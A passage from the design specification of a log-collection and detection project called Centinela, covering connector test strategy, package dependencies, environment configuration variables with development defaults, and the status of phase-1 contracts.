| Connectors | Vitest + real PostgreSQL, an injected `fetch` and clock | pages built from Microsoft's documented format replayed through the connector: every record stored once across restarts, a failed transaction and failed pages; backoff, `Retry-After` and lost content without waiting; the token kept to the tenant's feed; no credential in any answer, audit row or log line (S17). `m365-network.test.ts` talks to HTTP servers on the test machine through Node's own `fetch`: redirects, answers without end and compressed ones (S17 review) |

Tests never call external networks: the test app gives connectors a `fetch` that fails, and the connector tests that use real sockets map Microsoft's host names to servers they start on `127.0.0.1`. Database tests use a throwaway schema.

## 14. Dependencies (installed by S0)

- Root (dev): `typescript`, `eslint`, `@eslint/js`, `typescript-eslint`, `eslint-plugin-react-hooks`, `eslint-plugin-react-refresh`, `globals`, `prettier`, `vitest`, `@vitest/coverage-v8`, `tsx`, `concurrently`.
- `packages/shared`: `zod`.
- `packages/server`: `express`, `helmet`, `express-rate-limit`, `pg`, `node-pg-migrate`, `pino`, `pino-http`, `yaml`, `uuid`, `re2-wasm`, `ipaddr.js`; dev: `@types/express`, `@types/pg`, `supertest`, `@types/supertest`, `pino-pretty`.
- `packages/web`: `react`, `react-dom`, `react-router`, `@tanstack/react-query`, `recharts`, `i18next`, `react-i18next`, `clsx`, `lucide-react`; dev: `vite`, `@vitejs/plugin-react`, `tailwindcss`, `@tailwindcss/vite`, `@testing-library/react`, `@testing-library/jest-dom`, `@testing-library/user-event`, `jsdom`, `msw`.
- `packages/loggen`: no runtime dependencies (own PRNG); uses `@centinela/shared` types.
- `packages/collector` (S16): `yaml`, `zod`, `ipaddr.js`, the server's own versions; nothing else at run time. Tests generate certificates with the `openssl` command.
- Later sessions may add: `argon2` (S6, added to `packages/server`), a CSP helper if needed (S6: not needed, the policy is a plain string in `packages/web/security/headers.ts`).

## 15. Configuration

| Variable | Development default | Notes |
| --- | --- | --- |
| `NODE_ENV` | `development` | `production` enables strict checks |
| `PORT` | `3000` | API server |
| `DATABASE_URL` | `postgres://centinela:centinela@localhost:5432/centinela` | |
| `LOG_LEVEL` | `info` | pino level |
| `INGEST_TOKEN` | `dev-ingest-token-change-me` | required, at least 32 characters, in production |
| `RULES_DIR` | `./rules` | |
| `CONTENT_DIR` | `./content` | S7 |
| `TRUST_PROXY` | `false` | set when behind a reverse proxy (rate limiting, lockout and audit by client IP): a hop count (1–32) or a comma-separated list of proxy addresses, subnets or `loopback`/`linklocal`/`uniquelocal`; `true` is refused (S6) |
| `ADMIN_USERNAME` | `admin` | S6; required in production |
| `ADMIN_PASSWORD_HASH` | argon2id hash of `centinela-dev` | S6; required in production (`npm run hash-password`), argon2id with m ≥ 19456 and t ≥ 2, never the development password |
| `SESSION_SECRET` | `dev-session-secret-change-me` | S6; keys session ids and CSRF tokens; required, at least 32 characters, in production |
| `SESSION_IDLE_MINUTES`, `SESSION_MAX_HOURS` | `120`, `12` | S6; idle and absolute session lifetime (at most 168 hours) |
| `LOGIN_MAX_FAILURES`, `LOGIN_LOCKOUT_MINUTES` | `5`, `15` | S6; per-IP sign-in lockout |
| `RATE_LIMIT_INGEST_PER_MINUTE`, `RATE_LIMIT_UPLOAD_PER_MINUTE`, `RATE_LIMIT_AUTH_PER_MINUTE` | `120`, `30`, `30` | S1's constants, moved to configuration in S6. Ingest is per token since S11; uploads and `/api/auth/*` per client IP, and the auth budget also limits ingest requests without a valid token, per client IP (§9) |
| `INGEST_MAX_PENDING` | `16` | S11; `/api/ingest` requests in progress at once before the next is `503` with `Retry-After` (§9); 1 to 1,000 |
| `INGEST_MAX_PENDING_PER_TOKEN` | `4` | S11; how many of those places one token may hold before its next request is `429` with `Retry-After` (§9); 1 to 1,000 |
| `REORDER_WINDOW_SECONDS` | `10` | S12; how far behind the newest event the reorder buffer waits (§6.2). Must exceed the shippers' flush interval plus clock differences between hosts; `0` evaluates on arrival; at most 3,600 |
| `REORDER_IDLE_MS` | `5000` | S12; with no ingest call for this long, everything buffered is evaluated. Must exceed the shippers' flush interval |
| `REORDER_MAX_EVENTS` | `100000` | S12; bound on buffered events (1,000 to 5,000,000) |
| `MAX_FUTURE_SKEW_SECONDS` | `86400` | S12; events dated further ahead of the receive time are rejected. The same day of tolerance RFC 3164 timestamps already have (§4.1); at most a week |
| `DETECTOR_CHECKPOINT_SECONDS` | `15` | S12; how often the detector's state is saved while it changes (§6.3) |
| `CONNECTOR_SECRET_KEY` | none | S17; 32 random bytes in base64 (`openssl rand -base64 32`), from which the key that seals connector credentials is derived (§2.6). Without it connectors neither run nor can be added, and the server says so at start-up. Changing it makes the stored secrets unreadable: each connector then asks for its secret again |
| `VITE_USE_MOCKS` | `false` | web: use MSW instead of the API |
| `COLLECTOR_CONFIG` | `collector.yml` | collector (S16): its YAML file, also `--config <path>`. Its keys are explained in `packages/collector/collector.example.yml`, and those of a sender in §2.4 |
| `COLLECTOR_TOKEN` | none | collector (S16): its ingest token; without it, the file `server.token_file` names |
| `COLLECTOR_LOG_LEVEL` | `info` | collector (S16): `debug`, `info`, `warn` or `error` |
| `VITE_PUBLIC_URL` | empty | web build: public origin of the dashboard for link previews (S7b-18); empty leaves the card tags out |

## 16. Phase 1 contracts (version 0.2)

**Status: planned.** This section is the contract for the sessions of phase 1 that are not built yet ([PLAN.md](PLAN.md), [ROADMAP.md](ROADMAP.md)). The session that builds a part moves it into the sections above (§2.3, §3, §4, §6, §8, §9, §12, §15) and removes it from here, so this section empties as phase 1 closes; the numbers of removed parts are not reused. A session may change a detail when building shows it is wrong: it records the change in its decision file and updates this section in the same pull request.

Built so far: S12 (organizations, streams, the ordering of live events and the detector checkpoint, which were §16.1 and §16.3 to §16.5) is now §6.2, §6.3 and §8.1. S11 (ingest v2, which was §16.2) is now §2.3, §4, §5.3, §8.2, §9, §12 and §15. S13 (the Windows event log, the `windows_event` and `sysmon` rows of §16.6) is now §3.1, §4, §4.3, §4.4 and §6.1. S14 (hosts and system alerts, which was §16.7) is now §2.5, §3.2, §4.4, §7.1, §8.3 and §9. S16 (syslog and the firewall, two rows of §16.6) is now §2.1, §2.4, §3.1, §4, §4.5, §4.6, §12, §13, §14 and §15. S15 (Sysmon for Linux and journald, two rows of §16.6) is now §2.1, §2.2, §3.1, §4, §4.3, §4.5, §4.7, §4.8, §12 and §13. S17 (the Microsoft 365 connector, the `m365_audit` row of §16.6 and `CONNECTOR_SECRET_KEY`, which was §16.8) is now §2.1, §2.3, §2.6, §3.1, §4, §4.9, §6.1, §8.4, §9, §12, §13 and §15.

### 16.6 Sources of phase 1

Every source this table listed is built and described in §4; its last rows were `sysmon_linux` and `journald` (S15) and `m365_audit` (S17).

Rules for every new parser: the event's own time and host when it carries them, the `IngestContext` otherwise; keys that are not valid field names are left out of `fields`; XML is read by a small parser for the one schema it expects, with no entities and no DOCTYPE; no library that evaluates what it reads.

